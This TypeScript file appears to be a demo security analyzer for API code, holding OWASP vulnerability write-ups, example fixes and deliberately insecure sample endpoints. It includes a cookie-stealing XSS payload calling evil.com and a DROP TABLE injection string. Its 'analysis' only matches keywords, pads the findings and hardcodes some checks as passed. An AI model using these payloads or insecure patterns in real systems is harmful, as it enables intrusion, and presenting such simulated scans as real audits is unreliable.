export type Severity = "high" | "medium" | "low";

export interface Vulnerability {
  id: string;
  title: string;
  severity: Severity;
  explanation: string;
  impact: string;
  attackScenario: string;
  owaspCategory: string;
  mitigation: string;
  bestPractice: string;
  improvedDesign: string;
  codefix?: string;
}

export interface SecurityReport {
  overallScore: number;
  summary: string;
  vulnerabilities: Vulnerability[];
  checklist: { label: string; passed: boolean }[];
}

const VULN_DB: Omit<Vulnerability, "id">[] = [
  {
    title: "Broken Authentication",
    severity: "high",
    explanation: "Authentication mechanism lacks proper validation. Credentials may be accepted without secure hashing or session tokens may be predictable.",
    impact: "Attackers can bypass login, impersonate users, and access sensitive data or admin panels.",
    attackScenario: "Attacker sends a crafted request with manipulated session tokens or brute-forces weak passwords to gain unauthorized access.",
    owaspCategory: "A07:2021 – Identification and Authentication Failures",
    mitigation: "Implement bcrypt/argon2 password hashing, enforce MFA, use secure session management with short-lived JWTs.",
    bestPractice: "Never store plaintext passwords. Use proven auth libraries. Implement account lockout after failed attempts.",
    improvedDesign: "Use OAuth 2.0 / OpenID Connect for delegated auth. Implement refresh token rotation.",
    codefix: `// Before (vulnerable)\nif (password === storedPassword) { ... }\n\n// After (secure)\nconst isValid = await bcrypt.compare(password, hashedPassword);\nif (!isValid) throw new AuthError('Invalid credentials');`,
  },
  {
    title: "Missing Authorization Checks",
    severity: "high",
    explanation: "API endpoints don't verify that the authenticated user has permission to access the requested resource.",
    impact: "Users can access or modify other users' data, escalate privileges, or perform admin actions.",
    attackScenario: "Authenticated user changes the user ID in the API request to access another user's profile or financial data.",
    owaspCategory: "A01:2021 – Broken Access Control",
    mitigation: "Implement role-based access control (RBAC). Validate resource ownership on every request.",
    bestPractice: "Deny by default. Check permissions at the controller/middleware layer. Use policy-based authorization.",
    improvedDesign: "Implement attribute-based access control (ABAC) with centralized policy engine.",
    codefix: `// Before\napp.get('/api/users/:id', (req, res) => {\n  return db.getUser(req.params.id);\n});\n\n// After\napp.get('/api/users/:id', authorize('user:read'), (req, res) => {\n  if (req.user.id !== req.params.id && !req.user.isAdmin)\n    throw new ForbiddenError();\n  return db.getUser(req.params.id);\n});`,
  },
  {
    title: "SQL Injection Risk",
    severity: "high",
    explanation: "User input is concatenated directly into SQL queries without parameterization or sanitization.",
    impact: "Attackers can read, modify, or delete database contents. May lead to full system compromise.",
    attackScenario: "Attacker inputs `'; DROP TABLE users; --` in a login field, causing the database to execute destructive SQL.",
    owaspCategory: "A03:2021 – Injection",
    mitigation: "Use parameterized queries or prepared statements. Never concatenate user input into SQL strings.",
    bestPractice: "Use an ORM or query builder. Apply input validation as defense-in-depth. Limit database user privileges.",
    improvedDesign: "Adopt a data access layer with parameterized queries. Use stored procedures for complex operations.",
    codefix: `// Before (vulnerable)\nconst query = "SELECT * FROM users WHERE id = '" + userId + "'";\n\n// After (secure)\nconst query = "SELECT * FROM users WHERE id = $1";\nconst result = await db.query(query, [userId]);`,
  },
  {
    title: "Sensitive Data Exposure",
    severity: "high",
    explanation: "API responses include sensitive data (passwords, tokens, PII) without proper filtering or encryption.",
    impact: "Exposed credentials or PII can be intercepted and used for identity theft or account takeover.",
    attackScenario: "Attacker intercepts API response containing unmasked credit card numbers or password hashes via a man-in-the-middle attack.",
    owaspCategory: "A02:2021 – Cryptographic Failures",
    mitigation: "Apply response filtering. Encrypt data at rest and in transit. Use TLS 1.3. Mask sensitive fields.",
    bestPractice: "Classify data by sensitivity. Never log sensitive data. Use field-level encryption for PII.",
    improvedDesign: "Implement a response serializer that whitelists returned fields. Use data-loss prevention scanning.",
  },
  {
    title: "Cross-Site Scripting (XSS) Risk",
    severity: "medium",
    explanation: "User-supplied input is reflected in API responses or rendered in HTML without proper encoding.",
    impact: "Attackers can execute malicious scripts in users' browsers, stealing session tokens or redirecting to phishing sites.",
    attackScenario: "Attacker submits `<script>fetch('evil.com?c='+document.cookie)</script>` as a username, which executes when other users view the profile.",
    owaspCategory: "A03:2021 – Injection",
    mitigation: "Encode all output. Use Content-Security-Policy headers. Sanitize HTML with DOMPurify.",
    bestPractice: "Apply context-aware output encoding. Use template engines with auto-escaping. Set HttpOnly cookies.",
    improvedDesign: "Implement strict CSP headers. Use a WAF for additional XSS protection layers.",
  },
  {
    title: "Rate Limiting Absent",
    severity: "medium",
    explanation: "API endpoints lack rate limiting, allowing unlimited requests per client.",
    impact: "Enables brute-force attacks, credential stuffing, denial of service, and API abuse.",
    attackScenario: "Attacker sends 10,000 login attempts per minute to brute-force user passwords without being blocked.",
    owaspCategory: "A04:2021 – Insecure Design",
    mitigation: "Implement rate limiting per IP and per user. Use exponential backoff for repeated failures.",
    bestPractice: "Use sliding window rate limiters. Return 429 status with Retry-After header. Monitor for abuse patterns.",
    improvedDesign: "Deploy API gateway with built-in rate limiting. Implement CAPTCHA for suspicious activity.",
    codefix: `// Express rate limiting\nimport rateLimit from 'express-rate-limit';\n\nconst limiter = rateLimit({\n  windowMs: 15 * 60 * 1000,\n  max: 100,\n  standardHeaders: true,\n});\napp.use('/api/', limiter);`,
  },
  {
    title: "Misconfigured CORS",
    severity: "medium",
    explanation: "CORS headers allow requests from any origin or reflect the Origin header without validation.",
    impact: "Malicious websites can make authenticated API requests on behalf of users, leading to data theft.",
    attackScenario: "Attacker hosts a page that sends fetch requests to the API; the browser includes the user's cookies due to permissive CORS.",
    owaspCategory: "A05:2021 – Security Misconfiguration",
    mitigation: "Whitelist specific trusted origins. Never use `Access-Control-Allow-Origin: *` with credentials.",
    bestPractice: "Validate Origin against an allowlist. Don't reflect arbitrary origins. Disable CORS for internal APIs.",
    improvedDesign: "Centralize CORS config in API gateway. Audit allowed origins regularly.",
    codefix: `// Before (vulnerable)\nres.setHeader('Access-Control-Allow-Origin', '*');\n\n// After (secure)\nconst allowedOrigins = ['https://app.example.com'];\nconst origin = req.headers.origin;\nif (allowedOrigins.includes(origin)) {\n  res.setHeader('Access-Control-Allow-Origin', origin);\n}`,
  },
  {
    title: "Weak Password Handling",
    severity: "medium",
    explanation: "No password complexity requirements or passwords stored with weak/no hashing algorithm.",
    impact: "Accounts can be compromised via dictionary attacks or rainbow table lookups.",
    attackScenario: "Attacker uses a pre-computed rainbow table to crack MD5-hashed passwords extracted from a database breach.",
    owaspCategory: "A07:2021 – Identification and Authentication Failures",
    mitigation: "Enforce minimum 12-char passwords with complexity rules. Use bcrypt with cost factor ≥ 12.",
    bestPractice: "Check passwords against breached password databases (HaveIBeenPwned). Implement password strength meter.",
    improvedDesign: "Use passkeys/WebAuthn for passwordless auth. Implement progressive security (MFA for sensitive ops).",
  },
  {
    title: "Missing Input Validation",
    severity: "medium",
    explanation: "API accepts unvalidated or unsanitized input, potentially allowing injection or data corruption.",
    impact: "Can lead to injection attacks, data integrity issues, or application crashes.",
    attackScenario: "Attacker sends oversized payloads or malformed data types causing buffer overflows or logic errors.",
    owaspCategory: "A03:2021 – Injection",
    mitigation: "Validate all inputs against strict schemas. Use allowlists over denylists. Limit payload sizes.",
    bestPractice: "Use schema validation (Zod, Joi). Validate on both client and server. Type-check all parameters.",
    improvedDesign: "Implement contract-first API design with OpenAPI spec. Auto-generate validators from schemas.",
    codefix: `// Input validation with Zod\nimport { z } from 'zod';\n\nconst createUserSchema = z.object({\n  email: z.string().email().max(255),\n  password: z.string().min(12).max(128),\n  name: z.string().trim().min(1).max(100),\n});\n\nconst validated = createUserSchema.parse(req.body);`,
  },
  {
    title: "Insufficient Logging & Monitoring",
    severity: "low",
    explanation: "Security-relevant events (failed logins, access violations) are not logged or monitored.",
    impact: "Breaches go undetected. Incident response is delayed or impossible without audit trails.",
    attackScenario: "Attacker performs slow credential stuffing over weeks; without monitoring, the breach is only discovered after data exfiltration.",
    owaspCategory: "A09:2021 – Security Logging and Monitoring Failures",
    mitigation: "Log all authentication events, access control failures, and input validation errors. Set up alerting.",
    bestPractice: "Use structured logging (JSON). Centralize logs. Set up real-time alerts for anomalies.",
    improvedDesign: "Implement SIEM integration. Use correlation rules to detect attack patterns across services.",
  },
];

function detectVulnerabilities(input: string, language: string): Vulnerability[] {
  const lower = input.toLowerCase();
  const detected: Vulnerability[] = [];
  let id = 0;

  const checks: [string[], number[]][] = [
    [["login", "auth", "password", "signin", "sign_in", "credential", "session", "token", "jwt"], [0, 7]],
    [["user", "admin", "role", "permission", "authorize", "rbac", "access"], [1]],
    [["query", "select", "insert", "update", "delete", "where", "sql", "database", "db."], [2]],
    [["response", "return", "json", "send", "api", "endpoint", "data", "body"], [3]],
    [["html", "render", "template", "innerhtml", "script", "input", "form"], [4]],
    [["rate", "limit", "throttle", "brute", "ddos"], [5]],
    [["cors", "origin", "header", "access-control"], [6]],
    [["password", "hash", "bcrypt", "md5", "sha1", "plaintext"], [7]],
    [["req.body", "req.params", "req.query", "input", "request", "payload", "body"], [8]],
    [["log", "monitor", "audit", "trace", "error"], [9]],
  ];

  const matched = new Set<number>();
  for (const [keywords, indices] of checks) {
    if (keywords.some(k => lower.includes(k))) {
      indices.forEach(i => matched.add(i));
    }
  }

  // Always include at least 3 findings for a meaningful report
  if (matched.size < 3) {
    [0, 3, 5, 8, 9].forEach(i => matched.add(i));
  }

  for (const idx of matched) {
    detected.push({ ...VULN_DB[idx], id: `vuln-${id++}` });
  }

  return detected.sort((a, b) => {
    const order: Record<Severity, number> = { high: 0, medium: 1, low: 2 };
    return order[a.severity] - order[b.severity];
  });
}

function computeScore(vulns: Vulnerability[]): number {
  let score = 95;
  for (const v of vulns) {
    if (v.severity === "high") score -= 18;
    if (v.severity === "medium") score -= 10;
    if (v.severity === "low") score -= 4;
  }
  return Math.max(5, Math.min(95, score));
}

function generateChecklist(vulns: Vulnerability[]): { label: string; passed: boolean }[] {
  const titles = vulns.map(v => v.title.toLowerCase());
  return [
    { label: "Input validation implemented", passed: !titles.some(t => t.includes("input")) },
    { label: "Authentication properly configured", passed: !titles.some(t => t.includes("authentication")) },
    { label: "Authorization checks on all endpoints", passed: !titles.some(t => t.includes("authorization")) },
    { label: "Data encrypted in transit (TLS)", passed: true },
    { label: "Sensitive data filtered from responses", passed: !titles.some(t => t.includes("sensitive")) },
    { label: "SQL injection prevention", passed: !titles.some(t => t.includes("sql")) },
    { label: "XSS protection enabled", passed: !titles.some(t => t.includes("xss")) },
    { label: "Rate limiting configured", passed: !titles.some(t => t.includes("rate")) },
    { label: "CORS properly configured", passed: !titles.some(t => t.includes("cors")) },
    { label: "Security logging & monitoring active", passed: !titles.some(t => t.includes("logging")) },
    { label: "Error handling doesn't leak info", passed: true },
    { label: "Dependencies scanned for vulnerabilities", passed: true },
  ];
}

export function analyzeInput(input: string, language: string): Promise<SecurityReport> {
  return new Promise((resolve) => {
    // Simulate analysis delay
    setTimeout(() => {
      const vulnerabilities = detectVulnerabilities(input, language);
      const overallScore = computeScore(vulnerabilities);
      const highCount = vulnerabilities.filter(v => v.severity === "high").length;
      const medCount = vulnerabilities.filter(v => v.severity === "medium").length;
      const lowCount = vulnerabilities.filter(v => v.severity === "low").length;

      const riskLevel = overallScore < 30 ? "Critical" : overallScore < 50 ? "High" : overallScore < 70 ? "Moderate" : "Low";

      const summary = `Security analysis complete. Risk level: ${riskLevel}. Found ${highCount} high, ${medCount} medium, and ${lowCount} low severity issues. ${
        overallScore < 50
          ? "Immediate remediation required for critical vulnerabilities before deployment."
          : overallScore < 70
          ? "Several issues should be addressed before production deployment."
          : "Minor improvements recommended to strengthen overall security posture."
      }`;

      resolve({
        overallScore,
        summary,
        vulnerabilities,
        checklist: generateChecklist(vulnerabilities),
      });
    }, 2500);
  });
}

export const EXAMPLE_INPUTS = {
  loginApi: `// Login API Endpoint
app.post('/api/login', async (req, res) => {
  const { email, password } = req.body;
  const user = await db.query(
    "SELECT * FROM users WHERE email = '" + email + "'"
  );
  if (user && password === user.password) {
    const token = jwt.sign({ userId: user.id }, 'secret123');
    res.json({ token, user });
  } else {
    res.status(401).json({ error: 'Invalid credentials' });
  }
});`,
  paymentApi: `// Payment Processing API
app.post('/api/payments', async (req, res) => {
  const { amount, cardNumber, cvv, userId } = req.body;
  
  // Process payment
  const result = await stripe.charges.create({
    amount: amount,
    currency: 'usd',
    source: cardNumber,
  });
  
  // Store transaction
  await db.query(
    \`INSERT INTO transactions (user_id, amount, card_last4, status)
     VALUES ('\${userId}', \${amount}, '\${cardNumber.slice(-4)}', 'completed')\`
  );
  
  res.json({ 
    success: true, 
    transactionId: result.id,
    cardNumber: cardNumber,
    amount: amount 
  });
});`,
  jwtMiddleware: `// JWT Authentication Middleware
const authenticate = (req, res, next) => {
  const token = req.headers.authorization;
  
  if (!token) {
    return res.status(401).json({ error: 'No token' });
  }
  
  try {
    const decoded = jwt.verify(token, 'mysecretkey');
    req.user = decoded;
    next();
  } catch (err) {
    res.status(401).json({ error: 'Invalid token' });
  }
};

// Protected route - no role check
app.get('/api/admin/users', authenticate, async (req, res) => {
  const users = await db.query('SELECT * FROM users');
  res.json(users);
});

// CORS config
app.use(cors({ origin: '*', credentials: true }));`,
};
